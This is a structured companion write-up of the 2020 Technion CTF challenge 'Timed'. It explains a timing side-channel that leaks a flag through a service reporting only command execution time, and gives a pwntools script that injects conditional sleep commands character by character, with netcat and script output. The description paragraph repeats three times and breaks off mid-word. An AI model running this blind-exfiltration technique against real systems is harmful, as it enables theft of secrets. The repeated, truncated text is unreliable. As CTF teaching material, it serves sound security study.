# Timed

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-411B5E5D58E2E827`
> Repository: Dvd848/CTFs
> Original path: 2020_Technion/Timed.md
> Source: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2020_Technion/Timed.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** 2020 Technion
**Difficulty:** 

## Description

Let's connect to the attached service: So this challenge has a similar concept to what we saw in Bashed, but instead of returning us the SHA256 of the command's output, we get its execution time. Just like before, our strategy will be to try and leak the flag character by character. For that, we'll need to somehow distinguish between the different characters based on their value. The sleep command seems like a great candidate: It simply postpones execution for the duration given to it: We can assume that we'll be able to iterate the flag character after character using the same technique we've used in Bashed: grep -h -r cstechnion | cut -c . So, given a character from the flag, how do we tim

## Concept

Let's connect to the attached service: So this challenge has a similar concept to what we saw in Bashed, but instead of returning us the SHA256 of the command's output, we get its execution time. Just like before, our strategy will be to try and leak the flag character by character. For that, we'll need to somehow distinguish between the different characters based on their value. The sleep command seems like a great candidate: It simply postpones execution for the duration given to it: We can assume that we'll be able to iterate the flag character after character using the same technique we've used in Bashed: grep -h -r cstechnion | cut -c . So, given a character from the flag, how do we tim

## Objective

Reproduce the documented solution for Timed and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution

## Tools

netcat, python, pwntools

## Phases

### exploitation: Solution

Let's connect to the attached service: So this challenge has a similar concept to what we saw in Bashed, but instead of returning us the SHA256 of the command's output, we get its execution time. Just like before, our strategy will be to try and leak the flag character by character. For that, we'll need to somehow distinguish between the different characters based on their value. The sleep command seems like a great candidate: It simply postpones execution for the duration given to it: We can as

```python
from pwn import *
import string
import itertools

def get_timing(r, commnad):
    r.sendlineafter("$ ", commnad)
    output = r.recvline()
    return output.decode("ascii").strip()

def connect():
    return remote("ctf.cs.technion.ac.il", 4015)

def get_flag():
    flag = ""

    r = connect()
    with log.progress('Leaking flag... ') as p:
        while True:
            try:
                for i in itertools.count(start = len(flag) + 1):
                    p.status(f"Brute-forcing character #{i}, partial flag: {flag}")
                    for ascii_val in range(ord(' '), ord("~")):
                        out = get_timing(r, f"if [ {ascii_val} -eq $(grep -h -r cstechnion |  cut -c {i} | tr -d '\\n' | od -A n -t d1 | xargs | cut -d ' ' -f1) ]; then sleep 1; fi")
                        out = out.replace("Execution Time: ", "")
                        if out[0] == '1':
                            flag += chr(ascii_val)
                            break
                    else:
                        raise RuntimeError("Can't find flag")
                
                    if flag[-1] == "}":
                        return flag
            except EOFError:
                log.info("Disconnected from server, reconnecting...")
                log.info(f"Flag so far: {flag}")
                r = connect()

flag = get_flag()
log.success(f"Flag: {flag}")
```

**Expected:** root@kali:/media/sf_CTFs/technion/Timed# nc ctf.cs.technion.ac.il 4015
$ ls -al
Execution Time: 0.006
...
root@kali:/media/sf_CTFs/technion/Timed# nc ctf.cs.technion.ac.il 4015
$ sleep 3
Execution Time: 3.005
...
root@kali:/media/sf_CTFs/technion/Timed# python3 solve.py
[+] Opening connection to ctf.cs.technion.ac.il on port 4015: Done
[+] Leaking flag... : Done
[*] Disconnected from server, reconnecting...
[*] Flag so far: cstec
[+] Opening connection to ctf.cs.technion.ac.il on port 4015: Done
[*] Disconnected from server, reconnecting...
[*] Flag so far: cstechnion
[+] Opening connection to ctf.cs.technion.ac.il on port 4015: Done
[*] Disconnected from server, reconnecting...
[*] Flag so far: <REDACTED_FLAG>
[+] Opening connection to ctf.cs.technion.ac.il on port 4015: Done
[*] Disconnected from server, reconnecting...
[*] Flag so far: <REDACTED_FLAG>
[+] Opening connection to ctf.cs.technion.ac.il on port 4015: Done
[*] Disconnected from server, reconnecting...
[*] Flag so far: <REDACTED_FLAG>
[+] Opening connection to ctf.cs.technion.ac.il on port 4015: Done
[+] Flag: <REDACTED_FLAG>

## Source

- Repository: `Dvd848/CTFs`
- Path: `2020_Technion/Timed.md`
- Commit: `eaad41f2cb9679fd9be8ce6ab36018ec48008228`
- URL: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2020_Technion/Timed.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
